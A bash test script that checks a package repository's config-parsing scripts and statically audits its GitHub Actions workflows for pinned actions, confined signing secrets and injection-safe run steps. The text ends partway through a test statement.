#!/usr/bin/env bash
# Unit tests for scripts/: bash tests/run.sh (from the repository root or anywhere).
set -uo pipefail
root=$(cd "$(dirname "$0")/.." && pwd)
pass=0 failed=0
ok() { pass=$((pass + 1)); }
bad() {
	failed=$((failed + 1))
	echo "FAIL: $*"
}
expect_eq() { if [[ $2 == "$3" ]]; then ok; else bad "$1: expected [$3], got [$2]"; fi; }
expect_fail() {
	local name=$1
	shift
	if "$@" >/dev/null 2>&1; then bad "$name: expected failure"; else ok; fi
}

T=$(mktemp -d)
trap 'rm -rf "$T"' EXIT

# anchor <file> <name> <line>: "<n> <m>", <n> the assignments to <name> in <file> (any
# indentation, any condition), <m> how many lines are exactly <line>: "1 1" when the one
# assignment is that literal line, with no override
anchor() { echo "$(grep -oE "(^|[^A-Za-z0-9_])$2=" "$1" | wc -l | tr -d ' ') $(grep -cxF -- "$3" "$1")"; }
# The harness runs a copy of scripts/ whose repo.sh and packages.sh read $T/repo.conf and
# $T/packages.conf (the one line that names each file substituted): both files are trust
# anchors (repo.conf pins pkg's source, packages.conf names the repositories a build is
# checked against), so the production scripts honour no environment override of either.
S="$T/scripts"
cp -R "$root/scripts" "$S"
sed "s|^conf=.*|conf=$T/repo.conf|" "$root/scripts/repo.sh" >"$S/repo.sh"
sed "s|^conf=.*|conf=$T/packages.conf|" "$root/scripts/packages.sh" >"$S/packages.sh"
expect_eq "the harness copies read the test configuration" \
	"$(grep -cxF "conf=$T/repo.conf" "$S/repo.sh") $(grep -cxF "conf=$T/packages.conf" "$S/packages.sh")" "1 1"
repo_line='conf=$(dirname "$0")/../repo.conf'
packages_line='conf=$(dirname "$0")/../packages.conf'
expect_eq "repo.sh: repo.conf is found from the script's own location, one literal line, no override" \
	"$(anchor "$root/scripts/repo.sh" conf "$repo_line")" "1 1"
expect_eq "packages.sh: packages.conf is found from the script's own location, one literal line, no override" \
	"$(anchor "$root/scripts/packages.sh" conf "$packages_line")" "1 1"
{ cat "$root/scripts/repo.sh"; echo '[ -z "${X:-}" ] || conf=$X'; } >"$T/mutant.sh"
expect_eq "anchor: the static check rejects an override" "$(anchor "$T/mutant.sh" conf "$repo_line")" "2 1"
sed 's|^conf=.*|conf=${REPO_CONF:-$(dirname "$0")/../repo.conf}|' "$root/scripts/repo.sh" >"$T/mutant.sh"
expect_eq "anchor: the static check rejects a default that an environment variable replaces" \
	"$(anchor "$T/mutant.sh" conf "$repo_line")" "1 0"
printf 'ABI=FreeBSD:9:amd64\nSERIES=1.1\nSERVE=FreeBSD:9:amd64/1.1\n' >"$T/decoy.conf"
printf 'os-decoy Org/decoy br net/decoy yes\n' >"$T/decoy-packages.conf"
expect_eq "repo.sh: REPO_CONF changes nothing" "$(REPO_CONF="$T/decoy.conf" sh "$root/scripts/repo.sh" target)" \
	"$(sh "$root/scripts/repo.sh" target)"
expect_eq "packages.sh: PACKAGES_CONF changes nothing" \
	"$(PACKAGES_CONF="$T/decoy-packages.conf" sh "$root/scripts/packages.sh" catalogue | tr '\n' ' ')" \
	"$(sh "$root/scripts/packages.sh" catalogue | tr '\n' ' ')"

# outside: on stdin markdown, out the lines a CommonMark renderer reads as markdown, outside every
# fenced code block (an opening fence: up to three spaces, three or more backticks or tildes; the
# closing one: as many or more of the same, nothing after but blanks); UNCLOSED if one never closes
outside() {
	awk '
		f == "" && match($0, /^ ? ? ?(```+|~~~+)/) {
			f = substr($0, RSTART, RLENGTH)
			sub(/^ +/, "", f)
			c = substr(f, 1, 1)
			close_re = "^ ? ? ?"
			for (i = 0; i < length(f); i++) close_re = close_re c
			close_re = close_re c "*[ \t]*$"
			next
		}
		f != "" { if ($0 ~ close_re) f = ""; next }
		{ print }
		END { if (f != "") print "UNCLOSED" }
	'
}

conf() { printf '%s\n' "$@" >"$T/packages.conf"; }
pk() { sh "$S/packages.sh" "$@"; }

# --- packages.sh -------------------------------------------------------------
conf '# comment' '' \
	'os-alpha  Org/plugins  br-alpha  net/alpha  yes' \
	'os-beta   Org/plugins  br-beta   net/beta   no' \
	'os-vendor .            main      vendor/v   yes'
expect_eq "row known" "$(pk row os-beta)" "Org/plugins br-beta net/beta no"
expect_fail "row unknown" pk row os-gamma
expect_eq "catalogue" "$(pk catalogue | tr '\n' ' ')" "os-alpha os-vendor "
conf 'os-alpha Org/plugins br net/alpha'
expect_fail "four fields" pk catalogue
conf 'os-alpha Org/plugins br net/alpha maybe'
expect_fail "bad catalogue flag" pk catalogue
conf 'os-alpha Org/plugins br net/a yes' 'os-alpha Org/plugins br net/b no'
expect_fail "duplicate" pk catalogue
conf 'os-alpha-2 Org/plugins br net/a yes'
expect_fail "name with -digit" pk row os-alpha-2
expect_fail "usage" pk
for bad in . .. net/.. ../alpha /net/alpha net/alpha/ net net/a/b Net/alpha net/al.pha; do
	conf "os-alpha Org/plugins br $bad yes"
	expect_fail "directory '$bad' is refused" pk row os-alpha
done
conf 'os-alpha Org/plugins br net/al-pha2 yes'
expect_eq "directory <category>/<name> is accepted" "$(pk row os-alpha)" "Org/plugins br net/al-pha2 yes"
expect_eq "real file: catalogue" "$(sh "$root/scripts/packages.sh" catalogue | tr '\n' ' ')" \
	"os-wg-client-tunnels os-mac-alias-cache os-wan-failover os-unbound-upstream os-legotypes "

# --- repo.sh -----------------------------------------------------------------
pin=3afd667df9bc8043d6b1a578bd63b6e4b49616d8
rc() {
	printf '%s\n' "$@" >"$T/repo.conf"
	printf '%s\n' "$@" | grep -q '^FRAMEWORK=' || echo "FRAMEWORK=$pin" >>"$T/repo.conf"
	printf '%s\n' "$@" | grep -q '^REQUIRE_IMMUTABLE_RELEASES=' || echo 'REQUIRE_IMMUTABLE_RELEASES=no' >>"$T/repo.conf"
}
rp() { sh "$S/repo.sh" "$@"; }
rc '# served repository' 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7 FreeBSD:15:amd64/27.1'
expect_eq "repo abi" "$(rp abi)" "FreeBSD:15:amd64"
expect_eq "repo series" "$(rp series)" "26.7"
expect_eq "repo target" "$(rp target)" "FreeBSD:15:amd64/26.7"
expect_eq "repo serve" "$(rp serve | tr '\n' ' ')" "FreeBSD:15:amd64/26.7 FreeBSD:15:amd64/27.1 "
expect_eq "repo tree" "$(rp tree)" "site/FreeBSD:15:amd64/26.7/latest"
expect_eq "repo tree of a served entry" "$(rp tree FreeBSD:15:amd64/27.1)" "site/FreeBSD:15:amd64/27.1/latest"
expect_fail "repo tree of an entry not served" rp tree FreeBSD:15:amd64/25.1
rc 'ABI=FreeBSD:16:amd64' 'SERIES=27.7' 'SERVE=FreeBSD:15:amd64/26.7 FreeBSD:16:amd64/27.7'
expect_eq "an ABI change keeps the old tree where firewalls on the old ABI look for it" \
	"$(rp tree FreeBSD:15:amd64/26.7)" "site/FreeBSD:15:amd64/26.7/latest"
expect_eq "an ABI change builds the new tree under the new ABI" "$(rp tree)" "site/FreeBSD:16:amd64/27.7/latest"
rc 'ABI=FreeBSD:15:amd64' 'SERIES=27.1' 'SERVE=FreeBSD:15:amd64/26.7'
expect_fail "SERVE must include the target" rp serve
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
expect_eq "repo immutable: no" "$(rp immutable)" "no"
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7' 'REQUIRE_IMMUTABLE_RELEASES=yes'
expect_eq "repo immutable: yes" "$(rp immutable)" "yes"
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7' 'REQUIRE_IMMUTABLE_RELEASES=maybe'
expect_fail "repo immutable: neither yes nor no" rp immutable
printf '%s\n' 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7' >"$T/repo.conf"
expect_fail "repo immutable: unset" rp immutable
expect_eq "the real repo.conf says yes: every package has republished since immutable releases" \
	"$(sh "$root/scripts/repo.sh" immutable)" "yes"
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
expect_eq "repo framework" "$(rp framework)" "$pin"
expect_eq "repo framework: the real repo.conf pins a 40-hex commit" \
	"$(sh "$root/scripts/repo.sh" framework | grep -Ecx '[0-9a-f]{40}')" "1"
for bad in 3afd667df "${pin^^}" "${pin}0" "${pin:0:39}g" ''; do
	rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7' "FRAMEWORK=$bad"
	expect_fail "repo framework: refuses '$bad'" rp framework
done
printf '%s\n' 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7' >"$T/repo.conf"
expect_fail "repo framework: refuses a missing value" rp framework
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7' "FRAMEWORK=$pin" "FRAMEWORK=$pin"
expect_fail "repo framework: refuses a value set twice" rp framework
ptconf=('ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7')
rc "${ptconf[@]}" "PKG_TOOL_COMMIT=$(printf 'a%.0s' {1..40})" "PKG_TOOL_SHA256=$(printf 'b%.0s' {1..64})"
expect_eq "repo pkg-tool-commit" "$(rp pkg-tool-commit)" "$(printf 'a%.0s' {1..40})"
expect_eq "repo pkg-tool-sha256" "$(rp pkg-tool-sha256)" "$(printf 'b%.0s' {1..64})"
rc "${ptconf[@]}" 'PKG_TOOL_COMMIT=aaaaaaa' "PKG_TOOL_SHA256=$(printf 'b%.0s' {1..64})"
expect_fail "repo pkg-tool-commit: an abbreviated commit" rp pkg-tool-commit
rc "${ptconf[@]}" 'PKG_TOOL_COMMIT=2.8.4' "PKG_TOOL_SHA256=$(printf 'b%.0s' {1..64})"
expect_fail "repo pkg-tool-commit: a tag, which can move" rp pkg-tool-commit
rc "${ptconf[@]}" "PKG_TOOL_COMMIT=$(printf 'A%.0s' {1..40})" "PKG_TOOL_SHA256=$(printf 'b%.0s' {1..64})"
expect_fail "repo pkg-tool-commit: upper case" rp pkg-tool-commit
rc "${ptconf[@]}" "PKG_TOOL_COMMIT=$(printf 'a%.0s' {1..40})" "PKG_TOOL_SHA256=$(printf 'b%.0s' {1..63})"
expect_fail "repo pkg-tool-sha256: 63 digits" rp pkg-tool-sha256
rc "${ptconf[@]}" "PKG_TOOL_COMMIT=$(printf 'a%.0s' {1..40})" "PKG_TOOL_SHA256=$(printf 'B%.0s' {1..64})"
expect_fail "repo pkg-tool-sha256: upper case" rp pkg-tool-sha256
rc "${ptconf[@]}"
expect_fail "repo pkg-tool-commit: unset" rp pkg-tool-commit
expect_fail "repo pkg-tool-sha256: unset" rp pkg-tool-sha256
expect_eq "the real repo.conf pins pkg's source" \
	"$(sh "$root/scripts/repo.sh" pkg-tool-commit >/dev/null && sh "$root/scripts/repo.sh" pkg-tool-sha256 >/dev/null; echo "rc=$?")" "rc=0"
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=26.7'
expect_fail "a SERVE entry without its ABI" rp serve
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERIES=27.1' 'SERVE=FreeBSD:15:amd64/26.7'
expect_fail "SERIES set twice" rp series
rc 'ABI=freebsd15' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
expect_fail "malformed ABI" rp abi
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26' 'SERVE=FreeBSD:15:amd64/26'
expect_fail "malformed series" rp series
expect_eq "real file: tree" "$(sh "$root/scripts/repo.sh" tree)" "site/FreeBSD:15:amd64/26.7/latest"
choices=$(awk '/^ *options:/ { o = 1; next } o && /^ *- / { print $2; next } o { exit }' \
	"$root/.github/workflows/publish.yml" | sort | tr '\n' ' ')
expect_eq "publish.yml offers exactly the catalogue" "$choices" \
	"$(sh "$root/scripts/packages.sh" catalogue | sort | tr '\n' ' ')"

# --- the workflows' shape (static) ---------------------------------------------------
# yflat <workflow>: the workflow as "<path><TAB><value>" lines, read as GitHub reads these
# workflows: block mappings and block sequences indented with spaces, plain keys, a value on
# the key's line or a | or > block. A sequence item is numbered from 1 (jobs.sign.steps.3.uses);
# each line of a block is a line of its own under its key's path; comments, blank lines and a
# " # comment" after a plain value are dropped. A line it cannot place prints as "?<TAB><line>",
# which the tests refuse, so no check passes on a shape it does not see. awk, not a YAML
# library: neither PyYAML nor yq is on both the Mac and the Ubuntu runner.
yflat() {
	awk '
		function path(i, p) {
			p = nm[1]
			for (i = 2; i <= d; i++) p = p "." nm[i]
			return p
		}
		function pop(n) { while (d > 0 && ind[d] >= n) d-- }
		function quoted(v) { return substr(v, 1, 1) == "\"" || substr(v, 1, 1) == q }
		# key(<column>, <text>): place a "key: value" or "key:" line; 0 if <text> is not one
		function key(n, s, k, v) {
			if (!match(s, /^[A-Za-z0-9_-]+:( |$)/)) return 0
			k = substr(s, 1, RLENGTH)
			sub(/: ?$/, "", k)
			v = substr(s, RLENGTH + 1)
			pop(n)
			d++
			ind[d] = n
			nm[d] = k
			sub(/^ +/, "", v)
			if (v ~ /^[|>][-+]?( +#.*)?$/) {
				blk = n
				bpath = path()
				return 1
			}
			if (!quoted(v)) sub(/ +#.*$/, "", v)
			sub(/ +$/, "", v)
			if (v != "") print path() "\t" v
			return 1
		}
		BEGIN { blk = -1; q = sprintf("%c", 39) }
		{
			if (blk >= 0) {
				if ($0 ~ /^ *$/) next
				match($0, /^ */)
				if (RLENGTH > blk) {
					l = $0
					sub(/^ +/, "", l)
					print bpath "\t" l
					next
				}
				blk = -1
			}
			if ($0 ~ /^ *(#.*)?$/) next
			match($0, /^ */)
			n = RLENGTH
			s = substr($0, n + 1)
			if (s ~ /^- /) {
				pop(n)
				p = path()
				d++
				ind[d] = n
				nm[d] = ++items[p]
				s = substr(s, 3)
				if (!key(n + 2, s)) {
					if (!quoted(s)) sub(/ +#.*$/, "", s)
					print path() "\t" s
				}
				next
			}
			if (!key(n, s)) print "?\t" $0
		}
	' "$1"
}
# yget <flattened> <path>: the values at exactly that path, one per line
yget() { awk -F'\t' -v p="$2" '$1 == p { print $2 }' <<<"$1"; }
# ymarks <flattened> <job>: one line per step of the job, in order, naming what it does: the
# action it uses (without @<ref>), each scripts/<name>.sh its run (or the VM's run) names and
# each $RUNNER_TEMP/<name>.sh as tmp:<name>.sh, "stage" if it reads PKG_SIGNING_KEY, "unstage"
# if it removes .signing; "-" for none of these
ymarks() {
	awk -F'\t' -v j="jobs.$2.steps." '
		function add(n, w) { if (index(" " m[n] " ", " " w " ") == 0) m[n] = m[n] (m[n] == "" ? "" : " ") w }
		index($1, j) == 1 {
			rest = substr($1, length(j) + 1)
			n = rest
			sub(/\..*/, "", n)
			n += 0
			if (n > max) max = n
			k = substr(rest, index(rest, ".") + 1)
			if (k == "uses") {
				u = $2
				sub(/@.*/, "", u)
				add(n, u)
			}
			if (k == "env.PKG_SIGNING_KEY") add(n, "stage")
			if (k == "run" || k == "with.run") {
				s = $2
				while (match(s, /(scripts|RUNNER_TEMP)\/[a-z0-9-]+\.sh/)) {
					w = substr(s, RSTART, RLENGTH)
					add(n, (w ~ /^RUNNER_TEMP/ ? "tmp:" : "") substr(w, index(w, "/") + 1))
					s = substr(s, RSTART + RLENGTH)
				}
				if ($2 ~ /rm -rf \.signing/) add(n, "unstage")
			}
		}
		END { for (i = 1; i <= max; i++) print (m[i] == "" ? "-" : m[i]) }
	' <<<"$1"
}
# ystep <marks> <word>: the number of the first step whose marks hold <word> (empty if none)
ystep() { awk -v w="$2" 'index(" " $0 " ", " " w " ") { print NR; exit }' <<<"$1"; }
# yjobs <flattened>: the workflow's jobs, in order
yjobs() { awk -F'\t' '$1 ~ /^jobs\./ { split($1, a, "."); if (!s[a[2]]++) print a[2] }' <<<"$1"; }
# foreign <flattened>: each uses: that is not actions/<name>@<full commit>, the one VM action at
# its pinned commit, or a workflow of this repository (the repository's Actions policy allows these only)
foreign() {
	local p v out=''
	while IFS=$'\t' read -r p v; do
		[[ $p == *.uses ]] || continue
		[[ $v =~ ^actions/[A-Za-z0-9_.-]+@[0-9a-f]{40}$ || $v == vmactions/freebsd-vm@a2f9a41fa97f6848b8c3b791087dfcdaa5b473ff ||
			$v =~ ^\./\.github/workflows/[A-Za-z0-9_.-]+\.ya?ml$ ]] || out+="$p=$v "
	done <<<"$1"
	printf '%s' "$out"
}
wf="$root/.github/workflows"
B=$(yflat "$wf/build.yml")
P=$(yflat "$wf/publish.yml")
C=$(yflat "$wf/canary.yml")
for w in build publish canary; do
	f=$(yflat "$wf/$w.yml")
	expect_eq "$w.yml: every line is read" "$(awk -F'\t' '$1 == "?"' <<<"$f")" ""
	expect_eq "$w.yml: no flow mapping, anchor, alias or tag" \
		"$(awk -F'\t' '$2 ~ /^[{&*!]/ && $2 != "{}"' <<<"$f")" ""
	expect_eq "$w.yml: every uses: line is read as a step's or a job's" \
		"$(awk -F'\t' '$1 ~ /^jobs\.[^.]+(\.steps\.[0-9]+)?\.uses$/ { n++ } END { print n + 0 }' <<<"$f")" \
		"$(awk '/^ *(- )?uses:/ { n++ } END { print n + 0 }' "$wf/$w.yml")"
	unpinned=''
	while IFS=$'\t' read -r p v; do
		[[ $p == *.uses ]] || continue
		[[ $v =~ ^[^@\ ]+@[0-9a-f]{40}$ ]] || unpinned+="$p=$v "
	done <<<"$f"
	if [[ $w == publish ]]; then
		expect_eq "$w.yml: every action pinned to a full commit, but the local build workflow" "$unpinned" \
			"jobs.build.uses=./.github/workflows/build.yml "
	else
		expect_eq "$w.yml: every action pinned to a full commit" "$unpinned" ""
	fi
	expect_eq "$w.yml: every action is GitHub's own, the pinned VM action or this repository's workflow" "$(foreign "$f")" ""
	unsafe=''
	while IFS=$'\t' read -r p v; do
		[[ $p =~ ^(jobs\.[^.]+\.steps\.[0-9]+)\.uses$ && $v == actions/checkout@* ]] || continue
		[[ $(yget "$f" "${BASH_REMATCH[1]}.with.persist-credentials") == false ]] || unsafe+="$p "
	done <<<"$f"
	expect_eq "$w.yml: every checkout leaves no token in .git" "$unsafe" ""
	if [[ $w != build ]]; then
		expect_eq "$w.yml: no signing key" "$(awk -F'\t' '($1 $2) ~ /PKG_SIGNING_KEY|\.signing/' <<<"$f")" ""
	fi
	# an expression in a run: is pasted into the script before it runs; values go through env:
	expect_eq "$w.yml: no \${{ in a run:" "$(awk -F'\t' '$1 ~ /\.run$/ && index($2, "${{") { print $1 }' <<<"$f")" ""
	if [[ $w != canary ]]; then
		# pkg 2.8.4, pkg-tool.sh's dependencies and ubuntu-apt.sh's ubuntu.sources are proven on 24.04
		mis=''
		for j in $(yjobs "$f"); do
			[[ -n $(yget "$f" "jobs.$j.uses") ]] && continue
			[[ $(yget "$f" "jobs.$j.runs-on") == ubuntu-24.04 ]] || mis+="$j "
		done
		expect_eq "$w.yml: every job runs on ubuntu-24.04" "$mis" ""
	fi
done
h40=$(printf 'a%.0s' {1..40})
printf 'jobs:\n  x:\n    steps:\n      - uses: %s\n      - uses: %s\n      - uses: %s\n      - uses: %s\n      - uses: %s\n      - uses: %s\n' \
	"someone/action@$h40" actions/checkout@v7 "actions/cache/save@$h40" docker://alpine:3 "vmactions/freebsd-vm@$h40" \
	"actions/checkout@$h40" >"$T/mutant.yml"
expect_eq "foreign: a third-party action, a tag, a sub-action, a container and another VM commit are refused" \
	"$(foreign "$(yflat "$T/mutant.yml")" | wc -w | tr -d ' ')" 5
expect_eq "canary.yml: no environment and no secret" "$(awk -F'\t' '$1 ~ /environment/ || $2 ~ /secrets/' <<<"$C")" ""

# publish.yml: the approved commit, passed on; the deploy and the release wait for the whole
# build workflow (its sign job included: a caller cannot name a called workflow's jobs)
expect_eq "publish.yml: a required commit input" \
	"$(yget "$P" on.workflow_dispatch.inputs.commit.type) $(yget "$P" on.workflow_dispatch.inputs.commit.required)" "string true"
expect_eq "publish.yml: the commit goes to the build workflow" "$(yget "$P" jobs.build.with.commit)" '${{ inputs.commit }}'
expect_eq "publish.yml: the environment's secret reaches the called workflow" "$(yget "$P" jobs.build.secrets)" inherit
expect_eq "publish.yml: no other secret" "$(awk -F'\t' '$2 ~ /secrets/' <<<"$P")" ""
expect_eq "publish.yml: deploy waits for build.yml, signing included" "$(yget "$P" jobs.deploy.needs)" build
expect_eq "publish.yml: release waits for the deploy" "$(yget "$P" jobs.release.needs)" "[build, deploy]"
expect_eq "build.yml: the tag comes from the review job" "$(yget "$B" on.workflow_call.outputs.tag.value)" \
	'${{ jobs.review.outputs.tag }}'
# the sha256 sums the review job showed, which only its runner can set, bind the files sign and
# release use to what the approver read
sums="pkg_sha256 manifest_sha256 source_sha256 build_sha256"
for o in $sums; do
	expect_eq "build.yml: the workflow passes on review's $o" "$(yget "$B" "on.workflow_call.outputs.$o.value")" "\${{ jobs.review.outputs.$o }}"
done
expect_eq "build.yml: a required commit input" \
	"$(yget "$B" on.workflow_call.inputs.commit.type) $(yget "$B" on.workflow_call.inputs.commit.required)" "string true"
# the release notes are the review job's lines, never the VM's
rm_=$(ymarks "$P" release)
expect_eq "publish.yml: release takes both artifacts, checks the build, then releases" "$(tr '\n' ',' <<<"$rm_")" \
	"actions/checkout,actions/download-artifact,actions/download-artifact,out-dir.sh review-sums.sh release.sh,"
expect_eq "publish.yml: release downloads package into out and review into review" \
	"$(for i in 2 3; do printf '%s=%s ' "$(yget "$P" "jobs.release.steps.$i.with.name")" "$(yget "$P" "jobs.release.steps.$i.with.path")"; done)" \
	"package=out review=review "
expect_eq "publish.yml: the release notes come from review/, not out/" \
	"$(yget "$P" jobs.release.steps.4.run | awk '/release\.sh create/ && /review\/source/ && /review\/build/ && !/out\/source|out\/build/ { print "review" }')" review
expect_eq "publish.yml: release checks the files against review's sums before it releases" \
	"$(yget "$P" jobs.release.steps.4.run | tr '\n' ';')" \
	'bash scripts/out-dir.sh "$PACKAGE" out;bash scripts/review-sums.sh check "$PACKAGE" out review;bash scripts/release.sh create out/*.pkg "$(cat review/source)" review/build;'
expect_eq "publish.yml: release takes the sums and the commit through env" \
	"$(for o in PKG MANIFEST SOURCE BUILD; do printf '%s ' "$(yget "$P" "jobs.release.steps.4.env.${o}_SHA256")"; done)$(yget "$P" jobs.release.steps.4.env.COMMIT)" \
	'${{ needs.build.outputs.pkg_sha256 }} ${{ needs.build.outputs.manifest_sha256 }} ${{ needs.build.outputs.source_sha256 }} ${{ needs.build.outputs.build_sha256 }} ${{ inputs.commit }}'

# build.yml: three jobs; build and review have no environment and no secret, sign has both;
# review and sign run only GitHub's actions and this repository's scripts
expect_eq "build.yml: the jobs" "$(yjobs "$B" | tr '\n' ' ')" "build review sign "
expect_eq "build.yml: sign names the release environment" "$(awk -F'\t' '$1 ~ /^jobs\.sign\.environment(\.name)?$/ { print $2 }' <<<"$B")" release
expect_eq "build.yml: only sign names an environment" "$(awk -F'\t' '$1 ~ /^jobs\.[^.]+\.environment/ && $1 !~ /^jobs\.sign\./ { print $1 }' <<<"$B")" ""
expect_eq "build.yml: secrets only in the sign job" "$(awk -F'\t' '$2 ~ /secrets/ && $1 !~ /^jobs\.sign\./ { print $1 }' <<<"$B")" ""
expect_eq "build.yml: the signing key only in the sign job" \
	"$(awk -F'\t' '($1 $2) ~ /PKG_SIGNING_KEY|\.signing/ && $1 !~ /^jobs\.sign\./ { print $1 }' <<<"$B")" ""
for j in review sign; do
	expect_eq "build.yml: $j uses only GitHub's actions" \
		"$(awk -F'\t' -v j="$j" '$1 ~ ("^jobs\\." j "\\.(.*\\.)?uses$") && $2 !~ /^actions\// { print $2 }' <<<"$B")" ""
done
expect_eq "build.yml: review uses three of them" "$(awk -F'\t' '$1 ~ /^jobs\.review\.(.*\.)?uses$/' <<<"$B" | wc -l | tr -d ' ')" 3
expect_eq "build.yml: sign uses four of them" "$(awk -F'\t' '$1 ~ /^jobs\.sign\.(.*\.)?uses$/' <<<"$B" | wc -l | tr -d ' ')" 4
expect_eq "build.yml: review waits for build" "$(yget "$B" jobs.review.needs)" build
expect_eq "build.yml: sign waits for review" "$(yget "$B" jobs.sign.needs)" review
expect_eq "build.yml: sign only for a catalogue build" "$(yget "$B" jobs.sign.if)" inputs.catalogue
expect_eq "build.yml: sign has a timeout" "$(yget "$B" jobs.sign.timeout-minutes | awk '/^[0-9]+$/ { print "minutes" }')" minutes
for j in build review sign; do
	expect_eq "build.yml: $j only reads the repository" \
		"$(awk -F'\t' -v p="jobs.$j.permissions" 'index($1, p) == 1 { print substr($1, length(p) + 2) "=" $2 }' <<<"$B")" "contents=read"
done
expect_eq "build.yml: only review has outputs, the tag and the four sums" \
	"$(awk -F'\t' '$1 ~ /^jobs\.[^.]+\.outputs\./ { print $1 "=" $2 }' <<<"$B" | tr '\n' ' ')" \
	'jobs.review.outputs.tag=${{ steps.check.outputs.tag }} jobs.review.outputs.pkg_sha256=${{ steps.sums.outputs.pkg_sha256 }} jobs.review.outputs.manifest_sha256=${{ steps.sums.outputs.manifest_sha256 }} jobs.review.outputs.source_sha256=${{ steps.sums.outputs.source_sha256 }} jobs.review.outputs.build_sha256=${{ steps.sums.outputs.build_sha256 }} '
expect_eq "build.yml: no ::error:: line repeats the commit as given" \
	"$(awk -F'\t' '$2 ~ /::error::/ && $2 ~ /COMMIT|inputs\.commit/' <<<"$B")" ""

# the build job shares its runner with the VM: after the VM only the out/ check, with a copy of
# out-dir.sh taken before the VM ran (the VM syncs the workspace back), and the upload
bm=$(ymarks "$B" build)
expect_eq "build: the steps in order" "$(tr '\n' ',' <<<"$bm")" \
	"actions/checkout,packages.sh,upstream.sh,framework-current.sh,out-dir.sh tmp:out-dir.sh,vmactions/freebsd-vm build-package.sh,tmp:out-dir.sh,actions/upload-artifact,"
vmstep=$(ystep "$bm" vmactions/freebsd-vm)
expect_eq "build: the VM runs build-package.sh and nothing else" \
	"$(yget "$B" "jobs.build.steps.$vmstep.with.run" | tr '\n' ';')" 'set -e;umask 022;sh scripts/build-package.sh "$PACKAGE" "$COMMIT";'
expect_eq "build: the VM gets no key, no pkg repo, no site/" \
	"$(awk -F'\t' -v p="jobs.build.steps.$vmstep." 'index($1, p) == 1 && $2 ~ /signing|KEY|pkg repo|site/' <<<"$B")" ""
expect_eq "build: out-dir.sh is copied out of the workspace just before the VM" \
	"$(yget "$B" "jobs.build.steps.$((vmstep - 1)).run")" 'cp scripts/out-dir.sh "$RUNNER_TEMP/out-dir.sh"'
expect_eq "build: the step after the VM runs exactly that copy on out/" \
	"$(yget "$B" "jobs.build.steps.$((vmstep + 1)).run")" 'bash "$RUNNER_TEMP/out-dir.sh" "$PACKAGE" out'
expect_eq "build: and then only the upload, of out/ as package" \
	"$(( $(wc -l <<<"$bm") - vmstep )) $(yget "$B" "jobs.build.steps.$((vmstep + 2)).with.name") $(yget "$B" "jobs.build.steps.$((vmstep + 2)).with.path")" \
	"2 package out/"

# the review job, on a runner the VM never touched: everything the approver reads, and the release
# notes' lines, made by this repository's scripts from its own checkout
rv=$(ymarks "$B" review)
expect_eq "review: the steps in order" "$(tr '\n' ',' <<<"$rv")" \
	"actions/checkout,plugin-source.sh,actions/download-artifact,out-dir.sh,upstream.sh,provenance.sh,release.sh,framework-current.sh,manifest.sh,ubuntu-apt.sh,summary.sh,review-sums.sh,actions/upload-artifact,"
expect_eq "review: the full history, for the last commit that changed this repository's package" \
	"$(yget "$B" jobs.review.steps.1.with.fetch-depth)" 0
expect_eq "review: downloads package into out" "$(yget "$B" jobs.review.steps.3.with.name) $(yget "$B" jobs.review.steps.3.with.path)" "package out"
expect_eq "review: the version check gives the tag" "$(yget "$B" "jobs.review.steps.$(ystep "$rv" release.sh).id")" check
expect_eq "review: the manifest goes to review/" \
	"$(yget "$B" "jobs.review.steps.$(ystep "$rv" manifest.sh).run" | tr '\n' ';')" 'bash scripts/manifest.sh "$PACKAGE" out;mv out/manifest review/manifest;'
fw_rv=$(ystep "$rv" framework-current.sh)
expect_eq "review: the framework is checked before the summary, and its line goes to it" \
	"$(yget "$B" "jobs.review.steps.$fw_rv.id") $(yget "$B" "jobs.review.steps.$(ystep "$rv" summary.sh).env.FRAMEWORK_LINE")" \
	'framework ${{ steps.framework.outputs.line }}'
for j in build review sign; do
	expect_eq "$j: the framework step reads GitHub with the run's token" \
		"$(yget "$B" "jobs.$j.steps.$(ystep "$(ymarks "$B" "$j")" framework-current.sh).env.GH_TOKEN")" '${{ github.token }}'
done
expect_eq "review: the framework step fails the job on a refusal, and prints why" \
	"$(yget "$B" "jobs.review.steps.$fw_rv.run" | head -1)" 'line=$(bash scripts/framework-current.sh) || { echo "$line"; exit 1; }'
expect_eq "review: the summary reads the plugin directory and its tree from the source step" \
	"$(yget "$B" "jobs.review.steps.$(ystep "$rv" summary.sh).env.PLUGIN_DIR") $(yget "$B" "jobs.review.steps.$(ystep "$rv" summary.sh).env.PLUGIN_TREE")" \
	'${{ steps.source.outputs.dir }} ${{ steps.source.outputs.tree }}'
for j in review sign; do
	expect_eq "$j: the source step outputs the directory and the tree, plugin-source.sh's two lines" \
		"$(yget "$B" "jobs.$j.steps.2.run" | tr '\n' ';')" \
		'src=$(bash scripts/plugin-source.sh "$PACKAGE" "$RUNNER_TEMP/source");echo "dir=$(sed -n 1p <<<"$src")" >> "$GITHUB_OUTPUT";echo "tree=$(sed -n 2p <<<"$src")" >> "$GITHUB_OUTPUT";'
done
expect_eq "review: the summary goes to the job's summary" \
	"$(yget "$B" "jobs.review.steps.$(ystep "$rv" summary.sh).run")" 'bash scripts/summary.sh "$PACKAGE" out review >> "$GITHUB_STEP_SUMMARY"'
expect_eq "review: the four sums, last, from the files it uploads" \
